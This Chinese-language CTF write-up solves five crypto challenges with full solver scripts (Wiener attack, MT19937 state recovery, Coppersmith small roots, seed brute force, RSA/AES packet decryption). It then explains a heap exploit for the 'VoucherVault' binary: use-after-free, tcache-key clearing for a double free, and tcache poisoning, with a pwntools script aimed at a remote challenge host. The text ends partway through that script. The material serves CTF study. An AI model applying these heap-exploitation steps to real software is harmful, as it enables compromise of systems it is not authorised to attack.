---
aliases:
  - "/knowledge/01-competition/competitions/ctf/%E9%A6%99%E6%B8%AFai/"
---
# Crypto
## RsaComb

### 题目信息

题目给了一个 RSA 加密脚本，主要输出如下：

```python
print(f"n = {n}")
print(f"c = {pow(m, e, n)}")
print(f"e = {str(e).encode()[:4]}")
```

这里并没有直接给出完整的公钥指数 `e`，只泄露了 `e` 十进制字符串的前 4 位：

```text
e = b'2543'
```

同时题目又给了一个所谓的 `gift_e`：

```python
gift_e = getPrime(224)
gift_d = inverse(gift_e, phi)
print(f"gift_e = {pow(e, gift_d, n)}")
```

注意这里输出的并不是真正的 `gift_e`，而是：

```python
pow(e, gift_d, n)
```

因为：

```python
gift_d * gift_e ≡ 1 mod phi
```

所以如果能够恢复真正的 `gift_e`，就可以计算：

```python
e = pow(output_gift_e, gift_e, n)
```

从而得到真正的 RSA 公钥指数 `e`。

---

### 漏洞分析

题目中私钥 `d` 的生成方式如下：

```python
while True:
    d = random.getrandbits(512)
    if gcd(d, phi) == 1 and 36 * pow(d, 4) < n and d.bit_length() > 401:
        break

e = inverse(d, phi)
```

关键条件是：

```python
36 * d^4 < n
```

也就是：

```text
d < n^(1/4) / sqrt(6)
```

这个范围满足 Wiener Attack 的小私钥攻击条件。

因此题目的核心就是：

1. 先恢复完整的 `e`
    
2. 再用 Wiener Attack 恢复 `d`
    
3. 最后解密 `c`
    

---

### 恢复 gift_e

题目后半部分给了一个排列谜题：

```python
Gift = Permutations(256).random_element()
while not good_magic_perm(Gift):
    Gift = Permutations(256).random_element()

print(Gift ** 3)
```

同时还有：

```python
print([
    x ^ y
    for x, y in zip(
        hashlib.sha3_512(b"RsaCombV2|" + str(Gift).encode()).digest(),
        str(gift_e).encode()[::-1],
    )
])
```

也就是说，只要我们能从 `Gift ** 3` 还原出 `Gift`，就可以得到 hash，然后异或恢复 `gift_e` 的一部分十进制字符串。

#### 排列开三次方

题目中的 `good_magic_perm` 保证了排列的循环长度都不是 3 的倍数：

```python
if any(length % 3 == 0 for length in lengths):
    return False
```

对于一个长度为 `L` 的循环，如果 `gcd(3, L) = 1`，那么 3 在模 `L` 意义下存在逆元。

已知：

```text
H = Gift^3
```

那么对每个循环长度 `L`，计算：

```python
r = inverse(3, L)
```

就有：

```text
Gift = H^r
```

因此可以逐个循环恢复原排列 `Gift`。

恢复 `Gift` 后，计算：

```python
sha3_512(b"RsaCombV2|" + str(Gift).encode()).digest()
```

再和题目给出的 xor 数组异或，即可得到：

```text
str(gift_e).encode()[::-1]
```

由于 `gift_e` 是 224-bit 素数，十进制长度为 68 位，而 SHA3-512 只有 64 字节，所以这里只泄露了反转后的前 64 位，也就是原十进制字符串的后 64 位。

恢复出的后 64 位为：

```text
5775848422016196357769760688563113241073632048720145589459829569
```

前面还缺 4 位，直接爆破即可。

爆破时加入两个条件：

```python
cand.bit_length() == 224
isprime(cand)
str(pow(output_gift_e, cand, n)).startswith("2543")
```

最终得到真正的 `gift_e`：

```text
21155775848422016196357769760688563113241073632048720145589459829569
```

---

### 恢复 e

有了真正的 `gift_e` 后，利用题目输出的：

```python
output_gift_e = pow(e, gift_d, n)
```

直接计算：

```python
e = pow(output_gift_e, gift_e, n)
```

因为：

```text
gift_d * gift_e ≡ 1 mod phi
```

所以：

```text
output_gift_e ^ gift_e ≡ e mod n
```

并且恢复出的 `e` 的确以 `2543` 开头，和题目泄露信息一致。

---

### Wiener Attack

对于 RSA 有：

```text
ed ≡ 1 mod phi
```

即：

```text
ed - kphi = 1
```

所以：

```text
e / n ≈ k / d
```

当 `d` 足够小时，`k/d` 会出现在 `e/n` 的连分数收敛分数中。

枚举 `e/n` 的收敛分数，得到候选 `k, d`，然后验证：

```python
phi = (e * d - 1) // k
```

接着利用：

```text
p + q = n - phi + 1
```

判断方程：

```text
x^2 - (p+q)x + n = 0
```

是否有整数解。如果能分解出 `p, q`，则说明 `d` 正确。

恢复出 `d` 后解密：

```python
m = pow(c, d, n)
```

得到 flag。

---

### EXP

```python
import re
import ast
from hashlib import sha3_512
from math import isqrt
from sympy import isprime


def i2b(x):
    return x.to_bytes((x.bit_length() + 7) // 8, "big")


def cycle_decomposition(perm):
    n = len(perm)
    vis = [False] * n
    cycles = []

    for i in range(n):
        if vis[i]:
            continue

        cur = i
        cyc = []

        while not vis[cur]:
            vis[cur] = True
            cyc.append(cur)
            cur = perm[cur] - 1

        cycles.append(cyc)

    return cycles


def cube_root_perm(perm):
    root = [0] * len(perm)

    for cyc in cycle_decomposition(perm):
        L = len(cyc)

        # 因为题目保证 L % 3 != 0，所以 inverse(3, L) 一定存在
        r = pow(3, -1, L)

        # root = perm ^ r
        for i, v in enumerate(cyc):
            root[v] = cyc[(i + r) % L] + 1

    return root


def continued_fraction(a, b):
    while b:
        q = a // b
        yield q
        a, b = b, a - q * b


def convergents(cf):
    n0, n1 = 0, 1
    d0, d1 = 1, 0

    for q in cf:
        n0, n1 = n1, q * n1 + n0
        d0, d1 = d1, q * d1 + d0
        yield n1, d1


def wiener_attack(e, n):
    for k, d in convergents(continued_fraction(e, n)):
        if k == 0:
            continue

        if (e * d - 1) % k != 0:
            continue

        phi = (e * d - 1) // k
        s = n - phi + 1
        delta = s * s - 4 * n

        if delta < 0:
            continue

        t = isqrt(delta)
        if t * t != delta:
            continue

        if (s + t) % 2 != 0:
            continue

        p = (s + t) // 2
        q = (s - t) // 2

        if p * q == n:
            return d

    return None


with open("output.txt", "r", encoding="utf-8") as f:
    data = f.read()

n = int(re.search(r"n = (\d+)", data).group(1))
c = int(re.search(r"c = (\d+)", data).group(1))
e_prefix = re.search(r"e = b'(\d+)'", data).group(1)

# 这里输出的 gift_e 实际是 pow(e, gift_d, n)
output_gift_e = int(re.search(r"a gift_e for you\s+gift_e = (\d+)", data).group(1))

lists = re.findall(r"\[[\s\S]*?\]", data)
perm_cube = ast.literal_eval(lists[0])
xor_list = ast.literal_eval(lists[1])

# 1. 从 Gift^3 还原 Gift
Gift = cube_root_perm(perm_cube)

# 2. 恢复 gift_e 的后 64 位
mask = sha3_512(b"RsaCombV2|" + str(Gift).encode()).digest()
suffix_rev = bytes(x ^ y for x, y in zip(xor_list, mask))
suffix = suffix_rev[::-1].decode()

print("[+] suffix =", suffix)

# 3. 爆破 gift_e 前 4 位
gift_e = None

for pre in range(1000, 10000):
    cand = int(str(pre) + suffix)

    if cand.bit_length() != 224:
        continue

    if not isprime(cand):
        continue

    e = pow(output_gift_e, cand, n)

    if str(e).startswith(e_prefix):
        gift_e = cand
        break

print("[+] gift_e =", gift_e)

# 4. 恢复真正的 RSA 公钥指数 e
e = pow(output_gift_e, gift_e, n)
print("[+] e prefix =", str(e)[:20])

# 5. Wiener Attack 恢复 d
d = wiener_attack(e, n)
print("[+] d bit length =", d.bit_length())

# 6. 解密
m = pow(c, d, n)
flag = i2b(m)

print("[+] flag =", flag)
```

---

## 运行结果

```text
[+] suffix = 5775848422016196357769760688563113241073632048720145589459829569
[+] gift_e = 21155775848422016196357769760688563113241073632048720145589459829569
[+] e prefix = 25432271159500343592
[+] d bit length = 510
[+] flag = b'flag{rsa_comb_v2_cube_root}'
```
## LuckyRand

### 题目信息

题目给了一个 `task.py`，核心逻辑是把 flag 和大量随机数据拼接后，使用 AES-CBC 加密。程序中直接输出了 `key` 和 `cipher`，但没有输出 `iv`。

最终解出的 flag 为：

```text
flag{75b24dd7-e758-4587-8d34-ccffbe81eb16}
```

---

### 分析题目代码

关键代码如下：

```python
from Crypto.Util.number import *
from Crypto.Cipher import AES 
from random import *

iv = long_to_bytes(getrandbits(128))

flag = ?
flag = flag + b'\x00' * (16 - (len(flag) % 16))

res = [long_to_bytes(getrandbits(128)) for _ in range(160)]
for i in range(len(res)):
    if len(res[i]) != 16:
        res[i] = b'\x00' * (16 - len(res[i])) + res[i]

plaintext = flag + b''.join(i for i in res)

key = long_to_bytes(getrandbits(128))
aes = AES.new(key, AES.MODE_CBC, iv)
cipher = aes.encrypt(plaintext)

print(key)
print(cipher)
```

可以看到：

1. `iv` 来自 `random.getrandbits(128)`；
    
2. flag 后面拼接了 160 个随机 128-bit 数据块；
    
3. `key` 也来自同一个 `random.getrandbits(128)`；
    
4. 程序输出了 `key` 和 `cipher`；
    
5. 没有输出 `iv`。
    

所以问题的核心是：**如何恢复 AES-CBC 的 IV**。

---

### CBC 模式下可以恢复大部分明文

AES-CBC 解密公式为：

```text
P_i = D_K(C_i) xor C_{i-1}
```

对于第一个块：

```text
P_0 = D_K(C_0) xor IV
```

因为 `IV` 未知，所以第一个明文块暂时不能直接恢复。

但是从第二个块开始，前一个密文块都是已知的，所以可以直接恢复：

```text
P_1, P_2, P_3, ...
```

解密后发现：

```text
P_1 = b'58-4587-8d34-ccf'
P_2 = b'fbe81eb16}\x00\x00\x00\x00\x00\x00'
```

可以判断 flag 被分成了 3 个 AES 块：

```text
P_0 = 未知
P_1 = 58-4587-8d34-ccf
P_2 = fbe81eb16}
```

后面的 160 个块就是题目中生成的随机数据 `res`。

---

### 随机数规律

题目使用的是 Python 标准库的 `random`，底层是 MT19937。

生成顺序为：

```text
iv  = getrandbits(128)
res = 160 次 getrandbits(128)
key = getrandbits(128)
```

而 `getrandbits(128)` 实际上会连续取 4 个 32-bit 的 MT19937 输出。

因此整体随机输出顺序可以看成：

```text
输出 0~3     -> iv
输出 4~643   -> res[0] ~ res[159]
输出 644~647 -> key
```

我们已经可以通过 CBC 解出后面的 160 个随机块 `res`，同时 `key` 也是已知的。

所以我们已知 MT19937 的连续输出：

```text
输出 4 ~ 输出 647
```

目标是反推出：

```text
输出 0 ~ 输出 3
```

也就是 IV。

---

### MT19937 状态恢复

MT19937 每个输出会经过 temper 操作，所以需要先写一个 `untemper` 函数，把输出值还原为内部状态值。

由于我们已知 `输出 4~627`，正好跨过一个状态周期，可以恢复当前 state 中的大部分内容。

其中：

```text
输出 4~623  -> 当前 state 的 index 4~623
输出 624~627 -> 下一轮 twist 后 state 的 index 0~3
```

缺失的是当前 state 的 index 0~3，也就是 IV 对应的 4 个输出。

利用 MT19937 的 twist 公式，可以从下一轮 state 的前 4 个值反推出当前 state 的前 4 个值。

关键点是 twist 中存在：

```text
y = (state[i] & 0x80000000) | (state[i+1] & 0x7fffffff)
```

也就是说，`y` 由当前 state 的最高位和下一个 state 的低 31 位拼接而成。

题目中已知足够多的连续状态，因此可以利用 twist 关系补回缺失的 `state[0]~state[3]`，再 temper 回去得到 IV。

---

### 完整解题脚本

```python
import re
import ast
from Crypto.Cipher import AES

N = 624
M = 397
A = 0x9908b0df
UPPER = 0x80000000
LOWER = 0x7fffffff


def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def unshift_right_xor(y, shift):
    x = 0
    for i in range(31, -1, -1):
        bit = (y >> i) & 1
        if i + shift <= 31:
            bit ^= (x >> (i + shift)) & 1
        x |= bit << i
    return x & 0xffffffff


def unshift_left_xor_mask(y, shift, mask):
    x = 0
    for i in range(32):
        bit = (y >> i) & 1
        if i - shift >= 0 and ((mask >> i) & 1):
            bit ^= (x >> (i - shift)) & 1
        x |= bit << i
    return x & 0xffffffff


def untemper(y):
    y = unshift_right_xor(y, 18)
    y = unshift_left_xor_mask(y, 15, 0xefc60000)
    y = unshift_left_xor_mask(y, 7, 0x9d2c5680)
    y = unshift_right_xor(y, 11)
    return y & 0xffffffff


def temper(y):
    y ^= y >> 11
    y ^= (y << 7) & 0x9d2c5680
    y ^= (y << 15) & 0xefc60000
    y ^= y >> 18
    return y & 0xffffffff


def inv_twist_part(z):
    """
    z = (y >> 1) ^ (A if y & 1 else 0)

    因为 A 的最高位是 1，所以可以通过 z 的最高位判断 y 的最低位。
    """
    if z & UPPER:
        return (((z ^ A) << 1) | 1) & 0xffffffff
    else:
        return (z << 1) & 0xffffffff


def block_to_words(b):
    """
    CPython 的 getrandbits(128) 每次取 4 个 32-bit 输出。
    第一个生成的 32-bit word 位于整数的低 32 位。
    long_to_bytes 会以大端形式输出，所以这里需要反过来拆。
    """
    x = int.from_bytes(b, "big")
    return [(x >> (32 * i)) & 0xffffffff for i in range(4)]


def words_to_block(words):
    x = 0
    for i, w in enumerate(words):
        x |= (w & 0xffffffff) << (32 * i)
    return x.to_bytes(16, "big")


# 读取 task.py，提取 key 和 cipher
with open("task.py", "r", encoding="utf-8") as f:
    data = f.read()

byte_literals = re.findall(r"b'(?:\\.|[^'])*'", data)

key = ast.literal_eval(byte_literals[-2])
cipher = ast.literal_eval(byte_literals[-1])

# ECB 解密每个密文块
aes_ecb = AES.new(key, AES.MODE_ECB)
dec = aes_ecb.decrypt(cipher)

cipher_blocks = [
    cipher[i:i + 16]
    for i in range(0, len(cipher), 16)
]

dec_blocks = [
    dec[i:i + 16]
    for i in range(0, len(dec), 16)
]

# CBC 中除了第一个块，其余明文都可以直接恢复
plain_blocks = [None]

for i in range(1, len(cipher_blocks)):
    plain_blocks.append(xor(dec_blocks[i], cipher_blocks[i - 1]))

print("[+] Known flag tail:")
print(plain_blocks[1])
print(plain_blocks[2])

# 第 0 块是 flag 开头，第 1、2 块是 flag 后半部分
# 第 3 块开始是 160 个随机块
random_blocks = plain_blocks[3:]

known_outputs = []

for block in random_blocks:
    known_outputs.extend(block_to_words(block))

# key 也是 getrandbits(128) 生成的，也加入已知输出
known_outputs.extend(block_to_words(key))

# known_outputs 对应 MT 输出 4 ~ 647
states = [untemper(x) for x in known_outputs]

# 当前 state 的 4~623 已知
state1 = [None] * N

for idx in range(4, N):
    state1[idx] = states[idx - 4]

# 下一轮 twist 后 state 的 0~3 已知
state2_first4 = states[620:624]

# 利用 twist 关系恢复 state1[1], state1[2], state1[3] 以及 state1[0] 的最高位
ys = []

for i in range(4):
    z = state2_first4[i] ^ state1[i + M]
    ys.append(inv_twist_part(z))

state1[1] = (ys[0] & LOWER) | (ys[1] & UPPER)
state1[2] = (ys[1] & LOWER) | (ys[2] & UPPER)
state1[3] = (ys[2] & LOWER) | (ys[3] & UPPER)

# 利用 MT19937 in-place twist 最后一项恢复 state1[0] 的低 31 位
z_last = state1[623] ^ state1[396]
y_last = inv_twist_part(z_last)

state1[0] = (ys[0] & UPPER) | (y_last & LOWER)

# 检查一下恢复是否一致
assert (ys[3] & LOWER) == (state1[4] & LOWER)

# state1[0:4] temper 后就是最开始 getrandbits(128) 的 4 个 32-bit 输出
iv_words = [temper(state1[i]) for i in range(4)]
iv = words_to_block(iv_words)

print("[+] IV:", iv.hex())

# 恢复第一个明文块
p0 = xor(dec_blocks[0], iv)

flag = p0 + plain_blocks[1] + plain_blocks[2]
flag = flag.rstrip(b"\x00")

print("[+] flag:", flag.decode())
```

---

### 运行结果

运行脚本后得到：

```text
[+] Known flag tail:
b'58-4587-8d34-ccf'
b'fbe81eb16}\x00\x00\x00\x00\x00\x00'
[+] IV: 5a0f97802b0f2e926bff2183adb4cfc5
[+] flag: flag{75b24dd7-e758-4587-8d34-ccffbe81eb16}
```
## Drift Writeup

### 题目分析

题目给了 `challenge.py` 和 `output.txt`。

核心代码如下：

```python
NBITS = 1024
PBITS = NBITS // 2
K_BOUND = 96
ERR_BITS = 150
E = 65537

p, q = prime_pair()
N = p * q
phi = (p - 1) * (q - 1)

k = rnd.randrange(2, K_BOUND + 1)
x = rnd.getrandbits(ERR_BITS)
a = k * phi + x

m = bytes_to_long(FLAG + urandom(4))
c = pow(m, E, N)
```

题目泄露了：

```text
N = ...
a = ...
e = 65537
c = ...
```

其中最关键的是：

```text
a = k * phi(N) + x
```

并且：

```text
2 <= k <= 96
x < 2^150
```

也就是说，`a` 是 `phi(N)` 的一个小倍数，只不过后面加了一个 150 bit 的小误差。

---

### 漏洞点

RSA 中：

```text
phi(N) = (p - 1)(q - 1)
       = N - p - q + 1
```

因此如果能得到 `phi(N)`，就可以得到：

```text
p + q = N - phi(N) + 1
```

再通过：

```text
p, q 是方程 X^2 - (p+q)X + N = 0 的两个根
```

直接分解 `N`。

本题中没有直接给 `phi(N)`，但给了：

```text
a = k * phi(N) + x
```

由于 `k` 很小，`x` 又远小于 `N`，所以可以先通过 `a / N` 估计出 `k`。

因为：

```text
phi(N) < N
```

所以：

```text
a = k * phi(N) + x ≈ k * N
```

并且 `x` 只有 150 bit，而 `N` 是 1024 bit 级别，因此误差对 `a / N` 几乎没有影响。

所以：

```python
k = ceil(a / N)
```

即可恢复出真正的 `k`。

实际得到：

```text
k = 73
```

---

### 得到 phi 的近似值

有了 `k` 之后：

```python
phi0 = a // k
```

由于：

```text
a = k * phi + x
```

所以：

```text
phi0 = phi + floor(x / k)
```

也就是说，`phi0` 和真正的 `phi` 之间只差不到 `2^150`。

于是：

```python
S0 = N - phi0 + 1
```

因为：

```text
S = p + q = N - phi + 1
```

所以：

```text
S0 = S - floor(x / k)
```

也就是我们得到了 `p + q` 的一个近似值，误差小于 `2^150`。

---

### 由近似 p+q 推出 p 的高位

正常情况下，如果知道精确的：

```text
S = p + q
```

那么：

```text
D = S^2 - 4N = (p - q)^2
```

然后：

```text
p = (S + sqrt(D)) / 2
q = (S - sqrt(D)) / 2
```

本题中我们只有近似的 `S0`，所以先计算：

```python
D0 = S0^2 - 4 * N
T0 = isqrt(D0)
p0 = (S0 + T0) // 2
```

这里的 `p0` 是真正 `p` 的近似值。

题目源码里还特意限制了：

```python
if (p - q).bit_length() > 500:
    return p, q
```

也就是说，`p` 和 `q` 不是 Fermat-close 的，`p - q` 足够大。

这会让 `sqrt(D0)` 对误差的放大不至于太严重，因此 `p0` 和真正的 `p` 只差大约一百多 bit。

也就是说：

```text
p = p0 + r
```

其中：

```text
|r| < 2^180
```

这是一个很小的未知量。

---

### Coppersmith 恢复 p

现在问题变成：

```text
已知 N = p * q
已知 p 的高位近似 p0
未知低位 r 很小
p = p0 + r
```

因此：

```text
p0 + r ≡ 0 mod p
```

构造多项式：

```text
f(x) = p0 + x
```

它在模 `p` 意义下有一个小根 `r`。

由于：

```text
p ≈ N^0.5
r < 2^180 < N^0.25
```

满足 Coppersmith 小根攻击条件，可以直接用 Sage 的 `small_roots` 恢复 `r`。

---

### 解题脚本

```python
from sage.all import *
from math import isqrt, gcd

def long_to_bytes(n):
    res = b""
    while n:
        res = bytes([n & 0xff]) + res
        n >>= 8
    return res

N = 70348019346920225151438034957813493231231443364520695925697367812678267378897050570635325016789186427527627744652884686026189881979099100944176495081442955265380095121863635075531798834758389879382247088008659295375722841294856190557973505558251155261597518040032088590658055177065503199735664745204227888427

a = 5135405412325176436054976551920385005879895365610010802575907850325513518659484691656378726225610609209516825359660582079911861384474234368924884140945334509348765532424795469299266204346679735260094698493166169498311851100406909115273444255675286398694437571854269388837080201134630664629766706561917803344448

e = 65537

c = 9296542098018873044394759012765434299706576522096444493793810655415889697390132144995221239973859793936851932724715286107374874365336744786504435027863156982156088795593491345064398970849862482621588067098936463958310420017844272981803060478440169438214656457237359921285809149413605955223168775277392730747

# 1. 恢复 k
k = (a + N - 1) // N
print("[+] k =", k)

# 2. 得到 phi 的近似值
phi0 = a // k

# 3. 得到 p + q 的近似值
S0 = N - phi0 + 1

# 4. 得到 p 的近似值
D0 = S0 * S0 - 4 * N
T0 = isqrt(D0)

p0 = (S0 + T0) // 2
q0 = (S0 - T0) // 2

print("[+] p0 bits =", p0.bit_length())
print("[+] q0 bits =", q0.bit_length())

# 5. Coppersmith 小根恢复真正的 p
PR.<x> = PolynomialRing(Zmod(N))

X = 2^180

p = None

for approx in [p0, q0]:
    for sign in [1, -1]:
        f = approx + sign * x
        roots = f.small_roots(X=X, beta=0.5)

        for r in roots:
            candidate = Integer(approx + sign * r)
            g = gcd(candidate, N)

            if 1 < g < N:
                p = Integer(g)
                q = Integer(N // g)
                print("[+] p found")
                break

        if p:
            break

    if p:
        break

assert p is not None

# 6. RSA 解密
phi = (p - 1) * (q - 1)
d = inverse_mod(e, phi)

m = pow(c, d, N)
pt = long_to_bytes(int(m))

print("[+] plaintext =", pt)
print("[+] flag =", pt[:-4])
```

---

## 运行结果

```text
[+] k = 73
[+] p found
[+] plaintext = b'flag{rsa_exponent_transforms_need_error_bounds}....'
[+] flag = b'flag{rsa_exponent_transforms_need_error_bounds}'
```

因为加密前是：

```python
m = bytes_to_long(FLAG + urandom(4))
```

所以解密出来的明文最后 4 字节是随机填充，需要去掉。
## CardSeed

### 题目描述

题目给出一个被“奇怪打乱”的牌组文件，提示每张牌中藏有秘密的一部分，需要还原原本顺序并找出隐藏的 flag。

附件解压后只有一个主要文件：

```
ss.py
```

### 代码分析

打开 `ss.py`：

```
from random import *
import base64

key_number=randrange(999999)
flag=b'flag{}'
enc=list(base64.b64encode(flag))
seed(key_number)
shuffle(enc)
print(bytes(enc))
#b'mwCBYZmOByyj1mN2NxjYTYYQhWTLUN3ys2iTQFOIMjZZt2Qh3CiZO9z1'
```

可以看到程序逻辑是：

1. 先把 flag 进行 Base64 编码；
2. 将编码后的结果转成列表；
3. 使用 `random.seed(key_number)` 固定随机种子；
4. 用 `shuffle(enc)` 打乱顺序；
5. 输出打乱后的结果。

题目给出的密文是：

```
b'mwCBYZmOByyj1mN2NxjYTYYQhWTLUN3ys2iTQFOIMjZZt2Qh3CiZO9z1'
```

而 `key_number` 的范围是：

```
randrange(999999)
```

也就是 `0 ~ 999998`。

所以只需要爆破随机种子，模拟同样的 shuffle 顺序，然后反向还原即可。

### 解题思路

Python 的 `shuffle()` 是可复现的，只要 seed 相同，打乱顺序就相同。

假设原始 Base64 编码结果为 `origin`，打乱后得到 `enc`。

我们可以对每一个 seed：

1. 构造一个下标列表：

```
idx = [0, 1, 2, ..., n-1]
```

2. 对这个下标列表使用相同的 `seed()` 和 `shuffle()`；
3. 得到原数据被打乱后的下标映射；
4. 根据映射把密文放回原位置；
5. 尝试 Base64 解码；
6. 判断是否符合 `flag{}` 格式。

### 解题脚本

```
from random import seed, shuffle
import base64

cipher = b'mwCBYZmOByyj1mN2NxjYTYYQhWTLUN3ys2iTQFOIMjZZt2Qh3CiZO9z1'
n = len(cipher)

for key in range(999999):
    idx = list(range(n))

    seed(key)
    shuffle(idx)

    origin = [0] * n

    for shuffled_pos, original_pos in enumerate(idx):
        origin[original_pos] = cipher[shuffled_pos]

    origin = bytes(origin)

    try:
        flag = base64.b64decode(origin, validate=True)
    except Exception:
        continue

    if flag.startswith(b'flag{') and flag.endswith(b'}'):
        print("seed =", key)
        print(flag.decode())
        break
```

### 运行结果

```
seed = 614033flag{69d27b78-b762-406e-962d-c21afd6b0ba0}
```
## SimpleSocket

### 题目描述

一个轻量级客户端与服务端程序通过自定义通信流程保护返回信息。需要逆向分析交换逻辑，还原最终内容。

题目附件解压后得到 4 个文件：

```text
packet1
packet2
packet3
py
```

其中 `py` 是通信逻辑脚本，`packet1`、`packet2`、`packet3` 是抓取到的通信相关数据。

---

###  分析程序逻辑

查看 `py` 文件，核心代码如下：

```python
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP, AES
from Crypto.Util.Padding import pad, unpad
import os
import socket
import time

def generate_rsa_keys():
    key = RSA.generate(1024)
    private_key = key.export_key()
    public_key = key.publickey().export_key()
    return private_key, public_key

def client_logic(public_key):
    current_time = int(time.time())
    aes_key = os.urandom(16)
    cipher_rsa = PKCS1_OAEP.new(RSA.import_key(public_key))
    encrypted_aes_key = cipher_rsa.encrypt(aes_key)

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect(('localhost', 9999))
        s.sendall(encrypted_aes_key)
        encrypted_data = s.recv(1024)


def server_logic(private_key):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(('localhost', 9999))
        s.listen()

        conn, addr = s.accept()
        with conn:
            encrypted_aes_key = conn.recv(256)

            cipher_rsa = PKCS1_OAEP.new(RSA.import_key(private_key))
            aes_key = cipher_rsa.decrypt(encrypted_aes_key)

            flag = b"this is flag"
            cipher_aes = AES.new(aes_key, AES.MODE_ECB)
            encrypted_flag = cipher_aes.encrypt(pad(flag, AES.block_size))
            conn.sendall(encrypted_flag)
```

可以看出通信流程如下：

1. 服务端生成 RSA 密钥对；
    
2. 客户端随机生成 16 字节 AES key；
    
3. 客户端使用 RSA 公钥和 OAEP 填充加密 AES key；
    
4. 客户端把加密后的 AES key 发送给服务端；
    
5. 服务端用 RSA 私钥解密，得到 AES key；
    
6. 服务端使用该 AES key，以 AES-ECB 模式加密 flag；
    
7. 客户端接收加密后的 flag。
    

所以只要能够拿到：

- RSA 私钥；
    
- RSA 加密后的 AES key；
    
- AES 加密后的 flag；
    

就可以还原最终 flag。

---

### 判断三个 packet 的含义

观察附件文件：

#### packet1

`packet1` 长度为 96 字符，是十六进制字符串。

十六进制解码后长度为 48 字节，正好是 AES 加密后的数据长度。

因此判断：

```text
packet1 = AES-ECB 加密后的 flag
```

#### packet2

`packet2` 内容以如下格式开头：

```text
-----BEGIN RSA PRIVATE KEY-----\n
```

这是 RSA 私钥，但是里面的换行符被保存成了字符串形式的 `\n`，不是实际换行。

因此使用前需要执行：

```python
private_key = private_key.replace("\\n", "\n")
```

所以：

```text
packet2 = RSA 私钥
```

#### packet3

`packet3` 长度为 256 字符，是十六进制字符串。

十六进制解码后长度为 128 字节，符合 1024 位 RSA 加密结果长度。

因此判断：

```text
packet3 = RSA-OAEP 加密后的 AES key
```

---

###  编写解密脚本

根据上面的分析，解题流程为：

1. 读取 `packet2`，修复 PEM 私钥格式；
    
2. 读取 `packet3`，hex 解码；
    
3. 使用 RSA-OAEP 解密出 AES key；
    
4. 读取 `packet1`，hex 解码；
    
5. 使用 AES-ECB 解密；
    
6. 去掉 PKCS#7 padding，得到 flag。
    

解密脚本如下：

```python
from pathlib import Path
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

base = Path(".")

# packet1: AES 加密后的 flag
enc_flag = bytes.fromhex((base / "packet1").read_text().strip())

# packet2: RSA 私钥，注意修复 \n
private_key_pem = (base / "packet2").read_text().replace("\\n", "\n").encode()

# packet3: RSA-OAEP 加密后的 AES key
enc_aes_key = bytes.fromhex((base / "packet3").read_text().strip())

# 导入 RSA 私钥
private_key = serialization.load_pem_private_key(
    private_key_pem,
    password=None
)

# RSA-OAEP 解密 AES key
aes_key = private_key.decrypt(
    enc_aes_key,
    padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA1()),
        algorithm=hashes.SHA1(),
        label=None
    )
)

print("[+] AES key:", aes_key.hex())

# AES-ECB 解密 flag
decryptor = Cipher(
    algorithms.AES(aes_key),
    modes.ECB()
).decryptor()

plain_padded = decryptor.update(enc_flag) + decryptor.finalize()

# 去除 PKCS#7 padding
pad_len = plain_padded[-1]
plain = plain_padded[:-pad_len]

print("[+] Plain:", plain.decode())
```

运行结果：

```text
[+] AES key: f9134243d20e0a1f4ab78466015d5efe
[+] Plain: flag{28b0e93d-1b8c-40ff-9075-2049102f1e26}
```

---

### 得到 flag

最终 flag 为：

```text
flag{28b0e93d-1b8c-40ff-9075-2049102f1e26}
```
# Pwn
## VoucherVault

### 题目描述

题目给了三个文件：

```text
voucher_vault
libc.so.6
ld-linux-x86-64.so.2
```

程序是一个典型的菜单堆题：

```text
1. Store voucher
2. Rewrite voucher
3. Inspect voucher
4. Discard voucher
5. Unlock vault
6. Exit
```

本地检查保护后可以看到：

```text
Full RELRO
Canary
NX
PIE
FORTIFY
SHSTK
IBT
```

属于比较现代的 `glibc` 堆利用环境。

---

### 漏洞点

程序核心逻辑有两个关键问题：

1. `discard` 在 `free(ptr)` 之后，没有把指针清空；
2. `inspect` 和 `rewrite` 仍然允许对已释放 chunk 继续读写。

也就是说这里存在标准的 `UAF`。

另外 `unlock vault` 的逻辑非常直接：

```c
if (*(uint64_t *)0x1337000 == 0xfeedfacecafebabe) {
    // open and print flag
}
```

程序启动时会固定执行一次：

```c
mmap(0x1337000, 0x1000, ...);
```

所以虽然二进制本身开了 `PIE`，但目标地址 `0x1337000` 是固定的，不需要额外泄漏程序基址。

---

### 利用思路

这题可以用一条非常干净的现代 `tcache` 利用链解决：

1. 先申请一个 `0x80` 大小的 chunk；
2. `free` 之后用 `inspect` 读取 tcache 单链表指针，拿到 safe-linking 相关泄漏；
3. 用 `rewrite` 把已释放 chunk 的 `tcache key` 清零，绕过新版 `glibc` 的 double free 检测；
4. 再次 `free` 同一块内存，制造 double free；
5. 取回 chunk 后改写 tcache `next` 指针，毒到固定映射地址 `0x1337000`；
6. 再分配两次，拿到指向 `0x1337000` 的伪 chunk；
7. 向该位置写入 `0xfeedfacecafebabe`；
8. 选择 `Unlock vault`，程序就会读取并输出 flag。

这里 safe-linking 的处理方式是：

```text
encoded_next = heap_leak ^ target
```

其中 `heap_leak` 就是 free 后通过 `inspect` 读出来的前 8 字节。

---

### EXP

```python
from pwn import *

context.binary = elf = ELF("./voucher_vault")
libc = ELF("./libc.so.6")
context.log_level = "info"

HOST = "36.213.142.162"
PORT = 23470
TARGET = 0x1337000
MAGIC = 0xfeedfacecafebabe
SIZE = 128


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process(
        ["./ld-linux-x86-64.so.2", "--library-path", ".", "./voucher_vault"],
        stdin=PIPE,
        stdout=PIPE,
    )


def menu(io, choice):
    io.recvuntil(b">> ")
    io.sendline(str(choice).encode())


def store(io, idx, size=SIZE):
    menu(io, 1)
    io.recvuntil(b"Index: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Size: ")
    io.sendline(str(size).encode())
    io.recvuntil(b"Voucher stored")


def rewrite(io, idx, data):
    menu(io, 2)
    io.recvuntil(b"Index: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Data: ")
    io.send(data.ljust(SIZE, b"\x00"))
    io.recvuntil(b"Voucher updated")


